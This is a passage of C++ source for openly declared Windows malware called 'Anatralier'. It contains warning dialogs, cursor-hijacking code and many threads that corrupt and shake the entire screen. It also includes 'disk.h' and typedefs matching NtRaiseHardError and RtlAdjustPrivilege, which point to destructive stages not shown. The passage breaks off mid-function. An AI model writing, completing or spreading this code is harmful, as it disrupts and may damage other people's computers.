// Anatralier.cpp : Defines the entry point for the application.
//
// shpxvatanmne.cpp : Определете точка влизане на приложението.
//
//
//shpxvatanmne.exe: Callback?
//my new malware, collab with UltraDasher965(my first collab, not fake collab like fuckass MazeIcon)

#include <iostream>
#include <stdio.h>
#include <windows.h>
#include <windowsx.h>
#include <math.h>
#include <stdlib.h>
#include <time.h>
#include <conio.h>
#include <windef.h>
#include <fstream>
#include <cstdlib>
#include <memory>
#include <iosfwd>
#include <string>
#include <tchar.h>
#include <ctime>
#include <cmath>
#include "disk.h"
#define M_PI 3.1415926535897932384626433832795028841971
#define RndRGB (RGB(rand() % 256, rand() % 256, rand() % 256))
#define RGBBRUSH (DWORD)0x1900ac010e
#define random rand
#define DESKTOP_WINDOW ((HWND)0)
#pragma comment(lib, "Winmm.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "msimg32.lib")
#pragma comment( linker, "/subsystem:\"windows\" /entry:\"mainCRTStartup\"" )
typedef NTSTATUS(NTAPI* NRHEdef)(NTSTATUS, ULONG, ULONG, PULONG, ULONG, PULONG);
typedef NTSTATUS(NTAPI* RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
LPCWSTR lpIconNames[] = { IDI_ERROR, IDI_INFORMATION, IDI_QUESTION, IDI_SHIELD, IDI_WARNING, IDI_WINLOGO };
LPCWSTR lpCursorNames[] = { IDC_APPSTARTING, IDC_ARROW, IDC_CROSS, IDC_HAND, IDC_HELP, IDC_IBEAM, IDC_ICON, IDC_NO, IDC_SIZE, IDC_SIZEALL, IDC_SIZENESW, IDC_SIZENS, IDC_SIZENWSE, IDC_SIZEWE, IDC_UPARROW, IDC_WAIT };
LPCWSTR msgboxtext = L"W̷a̸r̴n̷i̸n̵g̷!̸ T̸h̷i̵s̴ p̸r̷o̵g̸r̷a̷m̸ i̴s̷ a̶ c̷o̵m̷p̴u̸t̵e̷r̴ v̵i̶r̸u̵s̷ t̷h̸a̵t̸ k̶n̸o̷w̵n̶ a̸s̷ '̷̴̵̀Anatralier'.̶ I̷t̵ m̷a̸y̵ m̴a̷k̶e̸ y̷o̴u̸r̶ c̴o̵m̷p̷u̵t̴e̸r̷ c̸a̴n̴n̷o̸t̴ w̸o̴r̶k̴ n̶o̷r̴m̷a̵l̸l̷y̷.̴ W̷h̸e̸t̸h̴e̷r̷ t̷o̵ r̸u̵n̶ o̵r̴ n̴o̶t̷?̸  P̷l̴e̶a̸s̷e̴ d̸o̵n̷'̷t̸ m̷a̶l̴i̷c̸i̷o̵u̸s̴l̵y̷ o̵p̴e̴n̸ t̶h̷i̶s̴ p̷r̸o̷g̶r̸a̷m̴ o̶n̴ o̷t̵h̷e̸r̸ p̷e̵o̸p̷l̵e̶'̸s̴ o̵r̸ p̸u̴b̷l̵i̸c̸ c̷o̸m̴p̷u̸t̶e̷r̷s̸!̷ I̶f̷ y̸o̸u̴ a̵c̷c̸i̸d̷e̸n̷t̵a̸l̷l̸y̶ o̵p̸e̷n̸e̴d̴ i̵t̷,̷ p̴l̷e̵a̸s̶e̸ c̶l̵i̸c̵k̷ t̸h̴e̸ N̴/o̵̶ b̵u̸t̸t̴o̵n̶ t̶o̷ c̴a̷n̸c̴e̷l̷ t̶h̴e̴ r̷u̸n̷.̷ I̴f̷ y̷o̸u̴ w̴a̴n̸t̷ t̸o̶ r̵u̷n̶ i̴t̵,̸ p̷l̷e̵a̷s̸e̷ m̵a̷k̷e̶ s̷u̴r̵e̸ y̶o̸u̷ a̷r̸e̷ r̸u̵n̶n̷i̴n̸g̷ i̷t̷ o̴n̴ y̶o̸u̷r̴ o̷w̸n̶ c̵o̴m̵p̴u̷t̵e̸r̸,̴ o̷r̶ e̵n̸s̷u̷r̸e̷ t̷h̸a̷t̴ t̷h̷e̴ v̷i̸r̶u̷s̶ o̷n̷ t̸h̴i̷s̸ c̸o̴m̸p̵u̴t̸e̷r̸ i̷s̸ i̷n̴ a̷ s̵e̷c̸u̷r̴e̸ e̴n̸v̸i̷r̵o̷n̵m̸e̴n̷t̶ (̸s̸u̷c̴h̸ a̴s̸ a̸ v̷i̷r̸t̷u̸a̷l̸ m̷a̸c̴h̴i̵n̷e̷,̶ s̴a̸n̸d̷b̸o̷x̵,̷ e̴t̵c̷.̸)̷ a̸n̶d̸ t̶u̸r̷n̵ o̴f̷f̴ a̴l̷l̴ a̷n̷t̸i̷v̸i̸r̴u̸s̶ s̸o̷f̷t̷w̶a̵r̶e̴.̷ I̸f̷ y̸o̸u̷ a̵r̴e̸ r̸u̷n̷n̷i̷n̴g̶ t̵h̸i̷s̸ p̵r̵o̴g̷r̴a̴m̴ o̸n̵ o̷t̷h̵e̷r̴ p̸e̸o̸p̷l̷e̴'̶s̷ o̸r̴ p̵u̷b̴l̸i̴c̷ c̵o̷m̴p̸u̷t̴e̵r̸s̴,̷ p̴l̸e̴a̷s̵e̷ m̸a̷k̸e̸ s̸u̷r̷e̴ y̴o̷u̴ a̴r̵e̶ r̸u̵n̶n̸i̵n̸g̶ t̵h̷e̷ h̸a̷r̸m̸l̴e̴s̴s̸ e̷d̸i̵t̷i̷o̴n̶ o̴f̷ t̵h̸i̴s̶ p̴r̵o̷g̷r̷a̷m̷,̸ a̴n̶d̴ t̴h̵e̷n̴ c̵l̴i̷c̴k̵ t̷h̸e̴ Y̸e̸s̴ b̵u̸t̴t̷o̸n̴ t̶o̴ c̴o̵n̸t̵i̵n̵u̵e̴.̷";
LPCWSTR finalmsgboxtext = L"F̷i̸n̴a̷l̵ w̷a̸r̷n̶i̷n̸g̴!̷!̸!̶ D̸o̴ y̷o̸u̷ w̴a̸n̷t̷ t̵o̸ r̴e̷a̸l̷l̷y̷ r̴u̷n̷ ? ̸ A̷f̸t̶e̸r̸ r̸u̸n̴n̸i̸n̷g̸, ̴ y̴o̴u̷r̷ c̶o̷m̷p̵u̷t̴e̴r̸ m̴a̸y̴ n̸o̸t̷ w̷o̷r̶k̴ n̸o̴r̷m̸a̷l̴l̷y̷!̶ I̸f̴ y̵o̷u̸ r̴u̸n̷ t̴h̴e̶ h̸a̵r̷m̷f̸u̷l̴ e̸d̷i̸t̵i̴o̵n̴ o̷f̸ t̸h̵i̷s̸ p̵r̷o̷g̸r̷a̴m̸ o̷n̸ o̸t̵h̷e̸r̴ p̶e̷o̸p̴l̷e̷'̴s̸ o̵r̶ p̵u̸b̵l̶i̴c̷ c̸o̷m̴p̵u̵t̷e̸r̴s̶,̴ y̷o̵u̸ w̷i̷l̷l̴ b̵e̶ r̸e̷s̷p̵o̸n̸s̷i̸b̸l̷e̴ f̸o̷r̴ a̸n̸y̸ l̷o̴s̸s̴e̸s̷ a̷n̵d̴ l̴e̵g̷a̸l̸ l̴i̷a̸b̵i̷l̴i̷t̸i̸e̵s̷ c̵a̸u̸s̸e̸d̵ b̷y̷ r̸u̷n̴n̵i̴n̷g̷ t̷h̴i̸s̷ p̷r̸o̷g̵r̴a̸m̸!̶ T̴h̸e̴ a̸u̴t̷h̴o̷r̷ o̴f̴ t̷h̷i̷s̷ c̸o̸m̵p̸u̷t̴e̷r̵ v̴i̷r̸u̴s̸ Underwater Tiny Kong(@UnderwaterTinyKong / @UnderwaterTinyKongv1.5 / @UnderwaterTinyKongv2) i̸s̵n̷'̷t̸ r̷e̸s̷p̴o̴n̸s̸i̸b̴l̸e̷!̸!̷!";
LPCWSTR title = L"Anatralier.exe (NOSKID)";
LPCWSTR finaltitle = L"Anatralier.exe (NOSKID)";
using namespace std;
typedef union _RGBQUAD {
	COLORREF rgb;
	struct {
		BYTE b;
		BYTE g;
		BYTE r;
		BYTE Reserved;
	};
}_RGBQUAD, * PRGBQUAD;
typedef struct
{
	FLOAT h;
	FLOAT s;
	FLOAT l;
} HSL;
typedef union ColorTemp {
	COLORREF rgb;
	struct {
		BYTE b;
		BYTE g;
		BYTE r;
		BYTE unused;
	};
} *ColorTemps;
namespace Colors
{
	//These HSL functions was made by Wipet, credits to him!
	//OBS: I used it in 3 payloads

	//Btw ArTicZera created HSV functions, but it sucks unfortunatelly
	//So I didn't used in this malware.

	HSL rgb2hsl(RGBQUAD rgb)
	{
		HSL hsl;

		BYTE r = rgb.rgbRed;
		BYTE g = rgb.rgbGreen;
		BYTE b = rgb.rgbBlue;

		FLOAT _r = (FLOAT)r / 255.f;
		FLOAT _g = (FLOAT)g / 255.f;
		FLOAT _b = (FLOAT)b / 255.f;

		FLOAT rgbMin = min(min(_r, _g), _b);
		FLOAT rgbMax = max(max(_r, _g), _b);

		FLOAT fDelta = rgbMax - rgbMin;
		FLOAT deltaR;
		FLOAT deltaG;
		FLOAT deltaB;

		FLOAT h = 0.f;
		FLOAT s = 0.f;
		FLOAT l = (FLOAT)((rgbMax + rgbMin) / 2.f);

		if (fDelta != 0.f)
		{
			s = l < .5f ? (FLOAT)(fDelta / (rgbMax + rgbMin)) : (FLOAT)(fDelta / (2.f - rgbMax - rgbMin));
			deltaR = (FLOAT)(((rgbMax - _r) / 6.f + (fDelta / 2.f)) / fDelta);
			deltaG = (FLOAT)(((rgbMax - _g) / 6.f + (fDelta / 2.f)) / fDelta);
			deltaB = (FLOAT)(((rgbMax - _b) / 6.f + (fDelta / 2.f)) / fDelta);

			if (_r == rgbMax)      h = deltaB - deltaG;
			else if (_g == rgbMax) h = (1.f / 3.f) + deltaR - deltaB;
			else if (_b == rgbMax) h = (2.f / 3.f) + deltaG - deltaR;
			if (h < 0.f)           h += 1.f;
			if (h > 1.f)           h -= 1.f;
		}

		hsl.h = h;
		hsl.s = s;
		hsl.l = l;
		return hsl;
	}

	RGBQUAD hsl2rgb(HSL hsl)
	{
		RGBQUAD rgb;

		FLOAT r = hsl.l;
		FLOAT g = hsl.l;
		FLOAT b = hsl.l;

		FLOAT h = hsl.h;
		FLOAT sl = hsl.s;
		FLOAT l = hsl.l;
		FLOAT v = (l <= .5f) ? (l * (1.f + sl)) : (l + sl - l * sl);

		FLOAT m;
		FLOAT sv;
		FLOAT fract;
		FLOAT vsf;
		FLOAT mid1;
		FLOAT mid2;

		INT sextant;

		if (v > 0.f)
		{
			m = l + l - v;
			sv = (v - m) / v;
			h *= 6.f;
			sextant = (INT)h;
			fract = h - sextant;
			vsf = v * sv * fract;
			mid1 = m + vsf;
			mid2 = v - vsf;

			switch (sextant)
			{
			case 0:
				r = v;
				g = mid1;
				b = m;
				break;
			case 1:
				r = mid2;
				g = v;
				b = m;
				break;
			case 2:
				r = m;
				g = v;
				b = mid1;
				break;
			case 3:
				r = m;
				g = mid2;
				b = v;
				break;
			case 4:
				r = mid1;
				g = m;
				b = v;
				break;
			case 5:
				r = v;
				g = m;
				b = mid2;
				break;
			}
		}

		rgb.rgbRed = (BYTE)(r * 255.f);
		rgb.rgbGreen = (BYTE)(g * 255.f);
		rgb.rgbBlue = (BYTE)(b * 255.f);

		return rgb;
	}
}

int stage = 0;
int r = 0, g = 0, b = 0;
COLORREF Hue(int shift) { //credits to Malsteve527 for the Hue function
	switch (stage) {
	case 0:
		r = 255;
		b = 0;
		g < 255 ? g += shift : stage++;
		break;
	case 1:
		g = 255;
		b = 0;
		r > 0 ? r -= shift : stage++;
		break;
	case 2:
		g = 255;
		r = 0;
		b < 255 ? b += shift : stage++;
		break;
	case 3:
		b = 255;
		r = 0;
		g > 0 ? g -= shift : stage++;
		break;
	case 4:
		b = 255;
		g = 0;
		r < 255 ? r += shift : stage++;
		break;
	case 5:
		r = 255;
		g = 0;
		b > 0 ? b -= shift : stage = 0;
		break;
	}

	return RGB(r, g, b);
}

void InitDPI() {
	HMODULE hModule = LoadLibraryA("user32.dll");
	BOOL(WINAPI * SetProcessDPIAware)(VOID) = (BOOL(WINAPI*)(VOID))GetProcAddress(hModule, "SetProcessDPIAware");
	if (SetProcessDPIAware) {
		SetProcessDPIAware();
	}
	FreeLibrary(hModule);
}
int refreshscr() {
	HDC hdc = GetDC(0);
	int w = GetSystemMetrics(SM_CXSCREEN), h = GetSystemMetrics(SM_CYSCREEN);
	RedrawWindow(NULL, NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_ALLCHILDREN);
	InvalidateRect(0, 0, 0);
	BitBlt(hdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
	return 1;
}
DWORD xs;
VOID SeedXorshift32(DWORD dwSeed) {
	xs = dwSeed;
}
DWORD Xorshift32() {
	xs ^= xs << 13;
	xs ^= xs << 17;
	xs ^= xs << 5;
	return xs;
}
struct Point3D {
	float x, y, z;
};
float WrapAngle(float angle) {
	while (angle >= 360.0f) angle -= 360.0f;
	while (angle < 0.0f) angle += 360.0f;
	return angle;
}
void DrawEllipseAt(HDC hdc, int x, int y) {
	HINSTANCE HSHELL32 = LoadLibrary(_T("Shell32.dll"));
	HINSTANCE HIMAGERES = LoadLibrary(_T("Imageres.dll"));
	HINSTANCE HMORICONS = LoadLibrary(_T("Moricons.dll"));
	HINSTANCE HPIFMGR = LoadLibrary(_T("Pifmgr.dll"));
	HICON load[9] = { LoadIcon(HSHELL32, MAKEINTRESOURCE(1 + rand() % 336)),LoadIcon(HIMAGERES,MAKEINTRESOURCE(1 + (rand() % 365))),LoadIcon(NULL,MAKEINTRESOURCE(32512 + (rand() % 7))),LoadIcon(HMORICONS,MAKEINTRESOURCE(1 + (rand() % 38))),LoadIcon(HPIFMGR,MAKEINTRESOURCE(1 + (rand() % 113))),LoadCursor(NULL,MAKEINTRESOURCE(101 + rand() % 18)) ,LoadCursor(NULL,MAKEINTRESOURCE(32640 + rand() % 30)) ,LoadCursor(NULL,MAKEINTRESOURCE(32512 * rand() % 5)), LoadCursor(NULL,MAKEINTRESOURCE(32631)) };
	DrawIcon(hdc, x, y, load[rand() % 9]);
}
Point3D RotatePoints(Point3D point, float angleX, float angleY, float angleZ) {
	float cosX = cos(angleX), sinX = sin(angleX);
	float cosY = cos(angleY), sinY = sin(angleY);
	float cosZ = cos(angleZ), sinZ = sin(angleZ);
	float y = point.y * cosX - point.z * sinX;
	float z = point.y * sinX + point.z * cosX;
	point.y = y;
	point.z = z;
	float x = point.x * cosY + point.z * sinY;
	z = -point.x * sinY + point.z * cosY;
	point.x = x;
	point.z = z;
	x = point.x * cosZ - point.y * sinZ;
	y = point.x * sinZ + point.y * cosZ;
	point.x = x;
	point.y = y;
	return point;
}
void Draw3DCube(HDC hdc, Point3D center, float size, float angleX, float angleY, float angleZ, float colorA) {
	Point3D vertices[8] = {
		{-size, -size, -size},
		{size, -size, -size},
		{size, size, -size},
		{-size, size, -size},
		{-size, -size, size},
		{size, -size, size},
		{size, size, size},
		{-size, size, size},
	};
	POINT screenPoints[8];
	for (int i = 0; i < 8; ++i) {
		Point3D rotated = RotatePoints(vertices[i], angleX, angleY, angleZ);
		//COLORREF color = COLORHSL(colorA);
		int screenX = static_cast<int>(center.x + rotated.x);
		int screenY = static_cast<int>(center.y + rotated.y);
		screenPoints[i].x = screenX;
		screenPoints[i].y = screenY;
		DrawEllipseAt(hdc, screenX, screenY);
	}
	POINT polyline1[5] = { screenPoints[0], screenPoints[1], screenPoints[2], screenPoints[3], screenPoints[0] };
	Polyline(hdc, polyline1, 5);
	POINT polyline2[5] = { screenPoints[4], screenPoints[5], screenPoints[6], screenPoints[7], screenPoints[4] };
	Polyline(hdc, polyline2, 5);
	POINT connectingLines[8] = {
		screenPoints[0], screenPoints[4],
		screenPoints[1], screenPoints[5],
		screenPoints[2], screenPoints[6],
		screenPoints[3], screenPoints[7]
	};
	Polyline(hdc, &connectingLines[0], 2);
	Polyline(hdc, &connectingLines[2], 2);
	Polyline(hdc, &connectingLines[4], 2);
	Polyline(hdc, &connectingLines[6], 2);
}
int DrawIconFunction(int x, int y, int size, HICON hIcon) {
	HDC hdc = GetDC(0);
	DrawIconEx(hdc, x, y, hIcon, size, size, NULL, NULL, DI_NORMAL);
	ReleaseDC(0, hdc);
	DestroyIcon(hIcon); DeleteObject(hIcon);
	return 1;
}
VOID WINAPI CircleFunction(HDC hdc, int x, int y, int w, int h) {
	HRGN hrgn = CreateEllipticRgn(x, y, w + x, h + y);
	SelectClipRgn(hdc, hrgn);
	HBRUSH hBrush = CreateSolidBrush(RndRGB);
	SelectObject(hdc, hBrush);
	BitBlt(hdc, x, y, w, h, hdc, x, y, PATINVERT);
	DeleteObject(hrgn); DeleteObject(hBrush);
}
DWORD WINAPI CursorMoving(LPVOID lpParam) {
	HDC hdc = GetDC(NULL);
	int signX = 1, signY = 1, signX1 = 1, signY1 = 1, incrementor = 10, x = 10, y = 10, radius = 100, angle = 0, count = 0;
	POINT cursor;
	CURSORINFO pci;
	while (true)
	{
		hdc = GetDC(HWND_DESKTOP);
		pci.cbSize = sizeof(pci);
		GetCursorInfo(&pci);
		GetCursorPos(&cursor);
		x += incrementor * signX;
		y += incrementor * signY;
		SetCursorPos(x, y);
		int X = cursor.x + (radius * cos(angle * 3.1415926 / 14)), Y = cursor.y + (radius * tan(angle * 3.1415926 / 14));
		DrawIcon(hdc, X, Y, pci.hCursor);
		DrawIcon(hdc, cursor.x, cursor.y, pci.hCursor);
		if (y >= GetSystemMetrics(SM_CYSCREEN)) { signY = -1; }
		if (x >= GetSystemMetrics(SM_CXSCREEN)) { signX = -1; }
		if (y == 0) { signY = 2; }
		if (x == 0) { signX = 2; }
		angle++;
		if (count == 10) { count = 0; Sleep(1); }
		else { count++; }
		ReleaseDC(0, hdc);
		Sleep(10);
	}
	return 0;
}

LPCWSTR string() {
	srand(GetTickCount());
	WCHAR string[32];
	for (int i = 0; i < 32; i++) {
		string[i] = (WCHAR)(rand() % 256) + 1;
	}
	return string;
}

DWORD WINAPI shader1(LPVOID lpParam) { //credits to Sensist2K05
	HDC hdc = GetDC(NULL);
	HDC hdcCopy = CreateCompatibleDC(hdc);
	int screenWidth = GetSystemMetrics(SM_CXSCREEN);
	int screenHeight = GetSystemMetrics(SM_CYSCREEN);
	BITMAPINFO bmpi = { 0 };
	HBITMAP bmp;
	bmpi.bmiHeader.biSize = sizeof(bmpi);
	bmpi.bmiHeader.biWidth = screenWidth;
	bmpi.bmiHeader.biHeight = screenHeight;
	bmpi.bmiHeader.biPlanes = 1;
	bmpi.bmiHeader.biBitCount = 32;
	bmpi.bmiHeader.biCompression = BI_RGB;
	RGBQUAD* rgbquad = NULL;
	HSL hslcolor;
	bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
	SelectObject(hdcCopy, bmp);
	INT i = 0;
	while (1) {
		hdc = GetDC(NULL);
		StretchBlt(hdcCopy, 0, 0, screenWidth, screenHeight, hdc, 0, 0, screenWidth, screenHeight, SRCCOPY);
		RGBQUAD rgbquadCopy;
		for (int x = 0; x < screenWidth; x++) {
			for (int y = 0; y < screenHeight; y++) {
				int index = y * screenWidth + x;
				int Xii = x + y * i;
				int Yii = i + y & i;
				int fx = (int)((i * 4) + (i * 4) * cbrt(((Xii + i) ^ (Yii + i)) + (Yii + i)));
				rgbquadCopy = rgbquad[index];
				hslcolor = Colors::rgb2hsl(rgbquadCopy);
				hslcolor.h += fmod(fx / 400.f + y / screenHeight * .2f, 1.f); 
				hslcolor.h = (FLOAT)fmod((DOUBLE)hslcolor.h + (DOUBLE)(fx) / 10000.0f + 0.09f, 1.0f);
				hslcolor.s -= 0.1f;
				hslcolor.l = fmod(hslcolor.l + (fx % 25) / 100.0f, 2.0f);
				rgbquad[index] = Colors::hsl2rgb(hslcolor);
			}
		}
		i++;
		StretchBlt(hdc, 0, 0, screenWidth, screenHeight, hdcCopy, 0, 0, screenWidth, screenHeight, SRCCOPY);
		ReleaseDC(NULL, hdc);
		DeleteDC(hdc);
	}
	return 0x00;
}

DWORD WINAPI shader2(LPVOID lpParam) { //credits to Sensist2K05
	int time = GetTickCount();
	int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	RGBQUAD* data = (RGBQUAD*)VirtualAlloc(0, (w * h + w) * sizeof(RGBQUAD), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	for (int i = 0;; i++, i %= 3) {
		HDC desk = GetDC(NULL);
		HDC hdcdc = CreateCompatibleDC(desk);
		HBITMAP hbm = CreateBitmap(w, h, 1, 32, data);
		SelectObject(hdcdc, hbm);
		BitBlt(hdcdc, 0, 0, w, h, desk, 0, 0, SRCCOPY);
		GetBitmapBits(hbm, w * h * 4, data);
		int v = 0;
		BYTE byte = 0;
		if ((GetTickCount() - time) > 60000)
			byte = rand() % 0xff;
		for (int i = 0; w * h > i; i++) {
			INT x = i % w, y = i / w;
			if (i % h == 0 && rand() % 100 == 0)
				v = rand() % 120;
			((BYTE*)(data + i))[v % 3] += i * y * (x ^ y) + y;
		}
		SetBitmapBits(hbm, w * h * 4, data);
		BitBlt(desk, 0, 0, w, h, hdcdc, 0, 0, SRCCOPY);
		ReleaseDC(0, desk);
		DeleteObject(hbm);
		DeleteObject(hdcdc);
		DeleteObject(desk);
	}
	return 0;
}

DWORD WINAPI shell32(LPVOID lpParam) {
	while (1) {
		HDC hdc = GetDC(0);
		int x = GetSystemMetrics(0);
		int y = GetSystemMetrics(1);
		HINSTANCE lib = LoadLibraryA("shell32.dll");
		DrawIconEx(hdc, rand() % x, rand() % y, LoadIcon(lib, MAKEINTRESOURCE(rand() % 2048)), (rand() % 5 + 1) * GetSystemMetrics(11), (rand() % 5 + 1) * GetSystemMetrics(12), 0, NULL, DI_NORMAL);
		ReleaseDC(0, hdc);
		Sleep(10);
	}
}

DWORD WINAPI shader3(LPVOID lpParam) { //credits to Sensist2K05, but with NOTSRCERASE
	int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	RGBQUAD* data = (RGBQUAD*)VirtualAlloc(0, (w * h + w) * sizeof(RGBQUAD), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE); int rgb = MAXDWORD64, v = 0, radius = 8.6; double angle = 0;
	HDC hdc, hdcMem; HBITMAP hbm;
	for (int i = 0;; i++, i %= 6) {
		hdc = GetDC(0);
		hdcMem = CreateCompatibleDC(hdc);
		hbm = CreateBitmap(w, h, 1, 32, data);
		SelectObject(hdcMem, hbm);
		BitBlt(hdcMem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
		GetBitmapBits(hbm, w * h * 4, data);
		for (int i = 0; w * h > i; i++) {
			int x = i % w, y = i / h;
			if (i % h == 0 && rand() % 100 == 0)
				v = 2 + rand() % 100;
			rgb ^= (int)data + ((x & y) | (x ^ y) + y);
			((BYTE*)(data + i))[v] = rgb;
		}
		float x = cos(angle) * radius;
		float y = asin(sin(angle)) * radius;
		SetBitmapBits(hbm, w * h * 4, data);
		BitBlt(hdc, 0, 0, w, h, hdcMem, x, y, NOTSRCERASE);
		DeleteObject(hbm);
		DeleteObject(hdcMem);
		ReleaseDC(0, hdc);
		DeleteObject(hdc);
		angle = fmod(angle + M_PI / radius, M_PI * radius);
	}
}

DWORD WINAPI shader4(LPVOID lpParam) { //credits to Sensist2K05, but i modified
	HDC hdc = GetDC(NULL);
	HDC hdcCopy = CreateCompatibleDC(hdc);
	int w = GetSystemMetrics(0);
	int h = GetSystemMetrics(1);
	BITMAPINFO bmpi = { 0 };
	HBITMAP bmp;
	bmpi.bmiHeader.biSize = sizeof(bmpi);
	bmpi.bmiHeader.biWidth = w;
	bmpi.bmiHeader.biHeight = h;
	bmpi.bmiHeader.biPlanes = 1;
	bmpi.bmiHeader.biBitCount = 32;
	bmpi.bmiHeader.biCompression = BI_RGB;
	RGBQUAD* rgbquad = NULL;
	HSL hslcolor;
	bmp = CreateDIBSection(hdc, &bmpi, DIB_RGB_COLORS, (void**)&rgbquad, NULL, 0);
	SelectObject(hdcCopy, bmp);
	INT i = 0;
	DOUBLE angle = 0.f;
	SetStretchBltMode(hdcCopy, 4);
	SetStretchBltMode(hdc, 4);
	while (true) {
		hdc = GetDC(NULL);
		StretchBlt(hdcCopy, 0, 0, w, h, hdc, 0, 0, w, h, SRCCOPY);
		RGBQUAD rgbquadCopy;
		for (int x = 0; x < w; x++) {
			for (int y = 0; y < h; y++) {
				int index = y * w + x;
				int cx = x - (w / 2);
				int cy = y - (h / 2);
				int zx = cos(angle) * cx - asin(sin(angle)) * cy;
				int zy = asin(sin(angle)) * cx + cos(angle) * cy;
				int fx = ((zx + i) & (zy + i) + (zy + i));
				rgbquadCopy = rgbquad[index];
				hslcolor = Colors::rgb2hsl(rgbquadCopy);
				hslcolor.h = (FLOAT)fmod((DOUBLE)hslcolor.h + (DOUBLE)(fx) / 10000.0 + 0.09, 1.0);
				hslcolor.s = 1.f;
				if (hslcolor.l < .1f) {
					hslcolor.l += .1f;
				}
				rgbquad[index] = Colors::hsl2rgb(hslcolor);
			}
		}
		i++; angle += 0.01f;
		StretchBlt(hdc, 0, 0, w, h, hdcCopy, 0, 0, w, h, SRCCOPY);
		ReleaseDC(NULL, hdc); DeleteDC(hdc);
	}
	return 0x00;
}

DWORD WINAPI shader5(LPVOID lpParam) { //credits to Sensist2K05
	int time = GetTickCount();
	int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	RGBQUAD* data = (RGBQUAD*)VirtualAlloc(0, (w * h + w) * sizeof(RGBQUAD), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	for (int i = 0;; i++, i %= 3) {
		HDC desk = GetDC(NULL);
		HDC hdcdc = CreateCompatibleDC(desk);
		HBITMAP hbm = CreateBitmap(w, h, 1, 32, data);
		SelectObject(hdcdc, hbm);
		BitBlt(hdcdc, 0, 0, w, h, desk, 0, 0, SRCCOPY);
		GetBitmapBits(hbm, w * h * 4, data);
		int v = 0;
		BYTE byte = 0;
		if ((GetTickCount() - time) > 60000)
			byte = rand() % 0xff;
		for (int i = 0; w * h > i; i++) {
			if (i % h == 0 && rand() % 100 == 0)
				v = rand() % 2;
			*((BYTE*)data + 4 * i + 2) = ((BYTE*)(data + i + 11))[9];
		}
		SetBitmapBits(hbm, w * h * 4, data);
		BitBlt(desk, 0, 0, w, h, hdcdc, 0, 0, SRCCOPY);
		ReleaseDC(0, desk);
		DeleteObject(hbm);
		DeleteObject(hdcdc);
		DeleteObject(desk);
	}
	return 0;
}

DWORD WINAPI trianglez(LPVOID lpParam) {
	int sx = 1, sy = 1;
	int incrementor = 10;
	int x = 10, y = 10;
	while (true) {
		HDC hdc = GetDC(0);
		x += incrementor * sx;
		y += incrementor * sy;
		HPEN hPen = CreatePen(PS_SOLID, 0, RGB(0, 0, 0));
		HPEN hOldPen = SelectPen(hdc, hPen);
		HBRUSH hBrush = CreateSolidBrush(Hue(3));
		HBRUSH hOldBrush = SelectBrush(hdc, hBrush);
		POINT vertices[] = { {x, y}, {x + 100, y + 100}, {x + 100, y} };
		Polygon(hdc, vertices, sizeof(vertices) / sizeof(vertices[0]));
		SelectBrush(hdc, hOldBrush);
		DeleteObject(hBrush);
		SelectPen(hdc, hOldPen);
		DeleteObject(hPen);
		if (y >= GetSystemMetrics(1)) {
			sy = -1;
		}
		if (x >= GetSystemMetrics(0)) {
			sx = -1;
		}
		if (y == 0) {
			sy = 1;
		}
		if (x == 0) {
			sx = 1;
		}
		Sleep(10);
		ReleaseDC(0, hdc);
	}
}

DWORD WINAPI sines(LPVOID lpParam) {
	HDC hdc = GetDC(0);
	int w = GetSystemMetrics(0);
	int h = GetSystemMetrics(1);
	HDC mdc = CreateCompatibleDC(hdc);
	HBITMAP hbit = CreateCompatibleBitmap(hdc, w, h);
	SelectObject(mdc, hbit);
	BitBlt(mdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
	for (int t = 0; ; t -= 40) {
		hdc = GetDC(0);
		for (int y = 0; y <= h; y++) {
			float x = asin(sin((y + t)) * (M_PI / 300)) * 25;
			BitBlt(hdc, x, y, w, 1, mdc, 0, y, SRCINVERT);
		}
		ReleaseDC(0, hdc); DeleteObject(hdc);
	}
	ReleaseDC(0, mdc); DeleteObject(mdc);
	DeleteObject(hbit);
}

DWORD WINAPI shader6(LPVOID lpParam) {
	int time = GetTickCount();
	int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	RGBQUAD* data = (RGBQUAD*)VirtualAlloc(0, (w * h + w) * sizeof(RGBQUAD), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	for (int i = 0;; i++, i %= 3) {
		HDC desk = GetDC(NULL);
		HDC hdcdc = CreateCompatibleDC(desk);
		HBITMAP hbm = CreateBitmap(w, h, 1, 32, data);
		SelectObject(hdcdc, hbm);
		BitBlt(hdcdc, 0, 0, w, h, desk, 0, 0, SRCCOPY);
		GetBitmapBits(hbm, w * h * 4, data);
		int v = 0;
		BYTE byte = 0;
		if ((GetTickCount() - time) > 60000)
			byte = rand() % 0xff;
		for (int i = 0; w * h > i; i++) {
			if (!(i % h) && !(rand() % 110))
				v = rand() % 25;
			int x = i % w, y = i / h;
			*((BYTE*)data + 4 * i + v) = (x ^ y) + y;
		}
		SetBitmapBits(hbm, w * h * 4, data);
		BitBlt(desk, 0, 0, w, h, hdcdc, 0, 0, SRCCOPY);
		ReleaseDC(0, desk);
		DeleteObject(hbm);
		DeleteObject(hdcdc);
		DeleteObject(desk);
	}
	return 0;
}

DWORD WINAPI shake(LPVOID lpParam) {
	while (true) {
		HDC hdc = GetDC(0);
		int w = GetSystemMetrics(0);
		int h = GetSystemMetrics(1);
		BitBlt(hdc, rand() % 10, rand() % 10, w, h, hdc, rand() % 10, rand() % 10, NOTSRCCOPY);
		ReleaseDC(0, hdc);
	}
}

DWORD WINAPI shader7(LPVOID lpParam) {
	HDC hdcScreen = GetDC(0), hdcMem = CreateCompatibleDC(hdcScreen);
	INT w = GetSystemMetrics(0), h = GetSystemMetrics(1);
	BITMAPINFO bmi = { 0 };
	PRGBQUAD rgbScreen = { 0 };
